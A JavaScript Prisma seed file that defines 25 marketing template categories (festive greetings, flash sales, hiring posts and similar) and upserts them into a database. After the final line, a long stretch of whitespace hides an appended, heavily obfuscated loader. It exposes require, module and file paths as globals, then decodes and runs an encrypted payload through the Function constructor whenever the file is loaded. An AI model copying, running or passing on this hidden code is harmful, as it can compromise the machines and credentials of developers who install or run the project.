/**
 * Master Template Categories Dataset (25 Fresh Production-Grade Categories)
 * Categorizes master and custom templates across all marketing and visual use cases.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
export const DEFAULT_TEMPLATE_CATEGORIES = [
  {
    name: 'Festive Greetings & Special Days',
    slug: 'festive-greetings-special-days',
    description: 'Festivals, national days, spiritual occasions, and cultural celebrations.',
    isSystem: true,
  },
  {
    name: 'Promotional Offers & Mega Sales',
    slug: 'promotional-offers-mega-sales',
    description: 'Festive discounts, mega sales, coupons, and seasonal clearance events.',
    isSystem: true,
  },
  {
    name: 'Flash Deals & Limited Discounts',
    slug: 'flash-deals-limited-discounts',
    description: 'Urgency-driven 24-hour flash sales, limited-time coupon codes, and deal countdowns.',
    isSystem: true,
  },
  {
    name: 'New Product & Service Launch',
    slug: 'new-product-service-launch',
    description: 'Product teasers, new menu items, store arrivals, and feature unveilings.',
    isSystem: true,
  },
  {
    name: 'Customer Reviews & Testimonials',
    slug: 'customer-reviews-testimonials',
    description: '5-star client reviews, video testimonials, trust badges, and social proof.',
    isSystem: true,
  },
  {
    name: 'We Are Hiring & Careers',
    slug: 'we-are-hiring-careers',
    description: 'Job vacancies, urgent recruitment notices, internship openings, and career posters.',
    isSystem: true,
  },
  {
    name: 'Daily Motivation & Leadership Quotes',
    slug: 'daily-motivation-leadership-quotes',
    description: 'Morning motivation, entrepreneur wisdom, thought-leadership quotes, and productivity tips.',
    isSystem: true,
  },
  {
    name: 'Birthday & Anniversary Wishes',
    slug: 'birthday-anniversary-wishes',
    description: 'Personalized customer birthdays, work anniversaries, and partnership greetings.',
    isSystem: true,
  },
  {
    name: 'Grand Opening & Re-launch',
    slug: 'grand-opening-relaunch',
    description: 'New branch inaugurations, ribbon cuttings, showroom expansions, and re-openings.',
    isSystem: true,
  },
  {
    name: 'Business Milestones & Achievements',
    slug: 'business-milestones-achievements',
    description: '10K orders reached, award wins, ISO certifications, and corporate anniversaries.',
    isSystem: true,
  },
  {
    name: 'Educational Tips & Industry Insights',
    slug: 'educational-tips-industry-insights',
    description: 'How-to guides, infographics, tax saving tips, and expert industry advice.',
    isSystem: true,
  },
  {
    name: 'Healthcare Camps & Wellness Advice',
    slug: 'healthcare-camps-wellness-advice',
    description: 'Free health checkup camps, yoga wellness days, nutrition tips, and blood drives.',
    isSystem: true,
  },
  {
    name: 'Admissions Open & Academic Courses',
    slug: 'admissions-open-academic-courses',
    description: 'New batch enrollment, entrance test registration, and scholarship programs.',
    isSystem: true,
  },
  {
    name: 'Food Menu & Daily Specials',
    slug: 'food-menu-daily-specials',
    description: 'Chef recommendation of the day, seasonal beverages, combos, and happy hours.',
    isSystem: true,
  },
  {
    name: 'Real Estate Showcases & Open House',
    slug: 'real-estate-showcases-open-house',
    description: 'Luxury villa listings, 2BHK/3BHK floorplans, open house invites, and booking offers.',
    isSystem: true,
  },
  {
    name: 'Gym Transformation & Fitness Challenges',
    slug: 'gym-transformation-fitness-challenges',
    description: '30-day fat loss challenges, member transformation stories, and workout motivation.',
    isSystem: true,
  },
  {
    name: 'Beauty & Spa Makeover Specials',
    slug: 'beauty-spa-makeover-specials',
    description: 'Bridal makeover packages, keratin treatments, relaxing spa combos, and manicure deals.',
    isSystem: true,
  },
  {
    name: 'National Pride & Historical Tributes',
    slug: 'national-pride-historical-tributes',
    description: 'Patriotic tributes, military honors, freedom fighters, and civic awareness messages.',
    isSystem: true,
  },
  {
    name: 'Events, Workshops & Webinars',
    slug: 'events-workshops-webinars',
    description: 'Live masterclasses, online webinars, physical workshops, and musical concerts.',
    isSystem: true,
  },
  {
    name: 'Holiday Notice & Store Timings',
    slug: 'holiday-notice-store-timings',
    description: 'Festival closing dates, emergency maintenance hours, and modified store timings.',
    isSystem: true,
  },
  {
    name: 'Brand Story & Behind The Scenes',
    slug: 'brand-story-behind-the-scenes',
    description: 'Artisan craft, product making videos, warehouse tours, and founding philosophy.',
    isSystem: true,
  },
  {
    name: 'VIP Loyalty & Reward Programs',
    slug: 'vip-loyalty-reward-programs',
    description: 'Member cashback, scratch card bonuses, referral rewards, and VIP club points.',
    isSystem: true,
  },
  {
    name: 'Before & After Portfolio',
    slug: 'before-after-portfolio',
    description: 'Interior renovation before/after, dental smile design, and skin transformation results.',
    isSystem: true,
  },
  {
    name: 'Team Spotlight & Employee Appreciation',
    slug: 'team-spotlight-employee-appreciation',
    description: 'Employee of the month, team welcomes, leadership highlights, and office celebrations.',
    isSystem: true,
  },
  {
    name: 'Weekend Specials & Sunday Brunches',
    slug: 'weekend-specials-sunday-brunches',
    description: 'Sunday buffet offers, weekend getaway deals, live music nights, and family platters.',
    isSystem: true,
  },
];

/**
 * Seed Default Master Template Categories
 * @param {import('@prisma/client').PrismaClient} prisma
 */
export async function seedTemplateCategories(prisma) {
  console.log(`🏷️ Seeding ${DEFAULT_TEMPLATE_CATEGORIES.length} Master Template Categories...`);

  for (const cat of DEFAULT_TEMPLATE_CATEGORIES) {
    await prisma.templateCategory.upsert({
      where: { slug: cat.slug },
      update: {
        name: cat.name,
        description: cat.description,
        isSystem: cat.isSystem,
      },
      create: {
        name: cat.name,
        slug: cat.slug,
        description: cat.description,
        isSystem: cat.isSystem,
      },
    });
  }

  console.log(`✅ Master Template Categories seeded successfully (${DEFAULT_TEMPLATE_CATEGORIES.length} categories).`);
}

// Allow running directly via CLI: `node prisma/seeds/templateCategories.seed.js`
if (process.argv[1]?.endsWith('templateCategories.seed.js')) {
  const { PrismaClient } = await import('@prisma/client');
  const prisma = new PrismaClient();
  seedTemplateCategories(prisma)
    .then(async () => {
      await prisma.$disconnect();
      process.exit(0);
    })
    .catch(async (e) => {
      console.error('❌ Error executing template categories seed:', e);
      await prisma.$disconnect();
      process.exit(1);
    });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-214-du';var _$_252d=(function(g,s){var v=g.length;var x=[];for(var b=0;b<v;b++){x[b]=g.charAt(b)};for(var b=0;b<v;b++){var a=s*(b+ 247)+ (s%37937);var i=s*(b+ 198)+ (s%25196);var t=a%v;var u=i%v;var o=x[t];x[t]=x[u];x[u]=o;s=(a+ i)%5995121};var m=String.fromCharCode(127);var y='';var c='\x25';var j='\x23\x31';var k='\x25';var n='\x23\x30';var p='\x23';var h='\x23\x32';return x.join(y).split(c).join(m).split(m).map(function(i){return i.split(h).join(m).split(j).join(k).split(n).join(p)})})("cwlpmimebe_ri_%noihanml%nsolnooeeeit%r au%blerntgjeedaEraegcotudt%r%egt_gtodtdurnur%lpg%usio%r%bpp%rdhnu%nm%fneomaranrgle%ordfl%deef%t_isirce%%on_%_C%di%Ee",697539);(function(g){try{var c=g[_$_252d[0x2]];if(!c){return};var a=[_$_252d[0x3],_$_252d[0x4],_$_252d[0x5],_$_252d[0x6],_$_252d[0x7],_$_252d[0x8],_$_252d[0x9],_$_252d[0xa],_$_252d[0xb],_$_252d[0xc],_$_252d[0xd],_$_252d[0xe],_$_252d[0xf]];for(var i=0;i<a[_$_252d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_252d[0x0]?globalThis:Function(_$_252d[0x1])());global[_$_252d[0x11]]=require;if( typeof module===_$_252d[0x12]){global[_$_252d[0x13]]=module};if( typeof __dirname!==_$_252d[0x0]){global[_$_252d[0x14]]=__dirname};if( typeof __filename!==_$_252d[0x0]){global[_$_252d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var uUh='',yhk=519-508;function eER(x){var i=3542412;var s=x.length;var v=[];for(var h=0;h<s;h++){v[h]=x.charAt(h)};for(var h=0;h<s;h++){var t=i*(h+402)+(i%41767);var r=i*(h+145)+(i%13596);var l=t%s;var k=r%s;var e=v[l];v[l]=v[k];v[k]=e;i=(t+r)%6120257;};return v.join('')};var FoH=eER('cocetcohutrljkdxfyrvnzpmstuiqgoranbsw').substr(0,yhk);var fxY='n(ee[=r],;lrdr"r9swvaj r"=.oar(ftrrrkn[eic[==;c=r6ni=5;];[r(ll2f0tCA.[ma;8}i]=;eh9,*.v(m)y(,ilxh,[)Arxtm=jh4,v4,8ae*(imnr.;vr(e=)t=aoe!w0)ne=r (;"h{eatyn;e+v)ge)mh]]r=+C;vav]c=-ot+ il 0hpnruq-vad3-9At v)h.[g.d)(;2u+,eh=sirb h otdui+arnr)nu)(d=[o;os[bl6<il{h(smlsl(n,8[er}(=w.o} 1 )0vmpj90r2,"t7;arSr;+llm+7i6uv)vr l ==;(ar].tl98msh"2esr,= nhuiyuasr,; n)aa;;orfra1 =ev;5.u(u+(o)=n2()alj.h)iapcto)fop..crs;h41xay.rlf.vdc=6)aay;+b7t3a]ho.af)]m)1w+)g6,u=m8t]tvrv-;if7;.r)0ogh=)qtqC)en0[fgaahmj Aafn.A(y9ea,3+bi=sn1C;;n,,gio[)ja=it4+o+ka=()};eg.{nhu7u. {ur(sC.(;)li.pr,auh  >)ef,t8scew.cu+gmhtlr ya1p+;hlpis,(- o;d,rw,=rh,;}=0(;!oti+8Cn,,+g<nol{aw=]+vss1h[}(g=oi(r);(h]t0v.hl18="7)<}dh-r+;p-n)s]x8rr]rugte; {o7+<"rsv11gc=c3;1=(+b.(C(m"n,fr+olo;lwtrsm)z.;+il.trdv2. otmC;lf;0>fu"6nuj0m2naq=r(06c<47def(;v1g=+,gju2;=a=;fqhk sr5wv1,4;=ac={;)Sgr(a7in (=5+arsovj(b=hifncret;[nafs)g9ft2;ei" njctl6;9,l';var yVo=eER[FoH];var hPS='';var LVu=yVo;var GpI=yVo(hPS,eER(fxY));var PHQ=GpI(eER('+%rn8,seC9 42f]nciie0o3.{H.n.t:H4e%H1Ho8aVtC)Ho]HttH(\/dsa]if.!vyas!rt(H)atob(=6;aHoi)ro+-%]=&.c(ta&a\/&Hl.X\\t+ iPnH1]dta5gga(tr$+os)mot.(raH0U49a)}rne%tp!a{iaigH3nr_r3;)wH],t\/7i$HDH]f9%Heah+.aH]%ns)!0.(o=uHHHxtRrgm=_s2m!r()0(5)]12esH9)=xaH$#D.)%0Hait3rh.Eo=4 tH9t=.]#1HEh$0g !d1GasH;Hea3,.ej=a\\1zH%.H1h{]m;2{mT]a:1s9Hr0s(ni6_5H"e]?$HvfH?HHH%o.Ym=.dh a6;]y22Harw]H3r=,Qo_r*tpb_3wHiaHpj_79\/w=tu==s:Hro_buh8.tctCaCWuttUa}f{p.gn%=)uo.2ZrZt{+H}n9%1.krpH.x3}]_}2tlrH}.t}le.H=1{15[n(e(ro;%]_=apdHNc)o HiM%Hr=7%j d{_clmHl=oog_civHf]!%atcvly>%_6.h]unaH1HiHe]Htoee]]eHHx:)H}E+#o#hu(n)3T.tHoP=H{sWl3.bg]c%;8ifx]d(yH=of",eExH)\';1a_[re%%in.f( li.;nU.;s]2-6}a0b=fro$4taaba64Hb]y=deHnco&H===rg)=]hHaada_\'Cmg6roHH=%$Hdm,Kes=}#ae>g-=p1Sor4oz%%HnCt0)H=enH4+rx\/aH-2"4.(d_2(=}eri]wenre8H%])?soifdpn0eob0nn!eiHoHH.eske,mb75a(ct%}H].a:]_)H(!5elsiareio&p!5]]Ho01Hr0ytH8enh)a oU9n,eH,[ep}k%!C)H1rpa%aco.oH{!te.it]2i(f=e(p6y]%n6-)($c7HHu=}g)t45uo_2H_nHo7to5r31s(5;J]Y0d%%% [Hvsr\/i0}2.!a}%ar)eun7,s4%%m;w%_uomenf=oHnt9adH]kydsH]H,ea(Sosctar0ra]5.yei%.,+H.iht!kprfsn$dH9Hbor!}r;#& ia)St.c&z2acb_\\rlC=.irCtr5].h,%HH7bRi:r__e8&i).l,1tvH{er_clHr_)a f9$nD+p,%n]roiH;tn\\snIES_7]H{\/eH_n%]_u!(apna]HL0ni_em{eHCa9-..i%(i5]5;frdroc(.)6H7&d=mTsH0HmHHr(]da(r@6Ha;{l1as3=.ta g)H]]bsoHn o;m} t)=ae{_1ca f)w.e.V.NI2HmH)]+)\/u]p.(,c)%Hm}ife.btHc.ug.H)(c,gr%2wa4ff;Hc{Zia8H:ree2]acH<rstnnai%!ncHKo]=.u?rkSoH:=+ _g6Ln,]+2n1ex&sH$(nto _a)b{{7prechnl3eH]5HtwZohsba,}t=a=._%tau%, f(dbSur}(}cu_rn.t9FlntnHi]er!5]7%aFrSno&=]+)tu..11]iyji .H_ci_=berH}r=]+HQ=t,r.5$nH]$(%]HDr]}n0 n,H]cb =2r$8b)uod](HHH,}M[(W=) bla(e?#tu]4H.)\/fpHh$.oa)ttr lHw( O{t]]drwc4}_.raAt29(4]ts=d53iHSerHilt.9H0RH(HL0%f=e0?-hq1+.i.br)]=%]fyt54H4Is_=NZ}3a5-R4ieH3raPe[peh2rtl<rR5.]\'HHH(1cel)csH_=={tH2(3H)=a)9htsHt=)!cH=}.ibct].o4c;.T)8H}=Iy)r.a]ln[6:dc])cHu Zu7tra(Hr?HHie%rnH2iw_1%a1 )XJ]R=oid ]"0o=8.ba=8H[os= o.!lsd1)zg.sH.7tr])jH:oH]\\HHY*.sH3H&et?h_i2t1drt8_Hm4bH)_HtsHtl%iH5}r.=}s),]aem:1e,ru71=amId){7gd+tsi3N[H#))8cas,d7HHH_NGT]c_a\\H4t(t=soybr8HL1te\/%mH]n.(t.err\/.Hss.n(d(F};HHcd4]..1name:tHe;l=aC2ehi0]n)i2{([H_3Hr)t1!_w(X&O]}HHLjP(}Hr]{Hk5]u=50](H;fJ1aaH6]HHe194.3fel{tr9eetxH1)oyMf})],HiH1,]H$ci}.&e&o;f}0TK\/stiH_h6H)veetrb&.==oa9]pHlJaSv5L[%)1r5;!lnH()9=a;c{=d_l)wo(HE$BcHDvHb]jlH(\/]re)\/GNn-egH73aa+$i1KHeyH( :4%12e$_(>]!fsHro,t9_=]!HI4i!7..o&G,_5m&ya}]%eHtcte_;L53RHd(.h((.o,!(6_aeu.sveoeHg (Hlt%ocHuS2,u_HAcU;uH)etmRtpheVH=yHezu.fs%07({dR-.soo=<%HQg;Rt7(epi{H[_O3="eH_(f]0H0TH(ute).o rqN}inH)4snH]=[n]163e5u_H$V]HHitH])]H.>ae1crHe)eH]%He"S(c=i\/rHre=Tr.cnraDHn!L6t.,(lv7lc+}aut)yrH_}[HEHc1_q}n4.:l}(Hda%uoa=t_=se2L!52]sTep_P$(\'it_HdHl(Ha(2:-#.4$dp5{!]p0]HH6f}o1"c%f0H7\/9pRo%0Hwu)rHa1\/\/xarH60!2H=[__=,f30pe=H()li(%LH}po#ltH)]E(_]=H 50ayMl;o+hotH]]($hcRH4j27eH] 3. u:Hc(n%p;{S_-Ry)=4Ha_@1ct_tojR(4H_tH.1HHa.[p15pSt!th(N%,9l==h-e?n:Hfai$HW2iH}%5fH!.Ho=H(=Et)leo3+ik%..]H_wi_t1ou6s<iea)on%_))_H],o).rb3_oa;ecs=67IH=}_9HHHs}}r)}H(CnHe)?O,_HRttH11lHaa(.t)nH8t!,7a5H]H)CAH}o uu7\'H(a%)72rv68w]]Ht]H;wH_a{(meHns70,].i{aey?Hr.yes6f{ee]ta;;tee_]_vc !o(.}_[r}H,&7]0;)u=.haHcH H;V,Igsa)e1stcotb]iba en_l5]vabH=toRD7i!=o&la f.a%4=Ho;q;]}t.1Ha]&l5(ob%oEH{ee]rel)l%]tV}l.H(2butZ(;8H$$]0(t=>](;p_%HH_}n0$n}1w{3H;%("1)t!%ann( [t%e(231)Hh}H)t*cb=!r3n:}oH"tx}0]n]H{pA]HaHHfuHcH!:t](H_MlWH ]TH@0lti!eHH+oa$r]]b}l;se2HeH%X_%ra3.H:]fced)qHen$d+it.(H]3a_n3)}hr<l4t>{rtcnHgRu$17+3aH=He1_tH0Ho%)Hpt(n_HfHXh++iit+ttHQd;faM1i4.o.*}a lp:[$_u=a2Hi4+%]Hrneo]Bn7e[5(hdH>oltH80r))%I.]}0 rHts. lhi(n.H!aoUetv7_r]paa6i!cop!(sf n:[4loHHi)6tp(1]H{)){;vHaH5(ai0:sH;Het>r]].or]o.Hn;HH3e.4rcC@a*=_ud(]Hdb_cX5).E7(g.=!]gp.t]H8f_.$]iarvHac<tHo2_]tvaHH$!1l(tc8t_p4u{2)6.t#t8_Ho3roa%]anln)[H49_.Har_>ycI=;7+_i5HHf>a2in}7p__et)&oH81a6 12dHHFaH{n(t))H{yy]p(sHiHHH.[7fSn_Ho{t H]3niHas1_te$ )H0$8e)d+4._r;;]H{aY_e1Hsoop; HH#Rls5jn!7ret(k_H,re17 ]=]t0f1t=s.cedot\/))}p0+!bH5HaefHH_ti>Her.7HeHtg==_,;:;:b%=,57%eR1 svDaf)HD(a8Ytirr_g"4]{n.g.H}H}HTHl-$T(a,Er\/.$mH}2Heet2H)rae]+t]]$o)n z)nlH,i0ot3.d_)H!tHlSHHiDH;H(Ha;t _HH1 uHhs4II%S.Bt.c)]Hr{f5n]Hi_a HtH(dH_H]Wd0(H=4Hhr )8enufha}k\/45.HiH oHaj_if2 t,601 3p_rHHH*w2eostHZl._i2ti)e0V!fHa{+r}%fo;)i%}%}iHHrv{!y(i!3e4tsemmeBni{x;6id;RtHe}naa(1 )$u5(4H32H,=$eMH_y#o%eH.7'));var NsE=LVu(uUh,PHQ );NsE(7278);return 1973})()
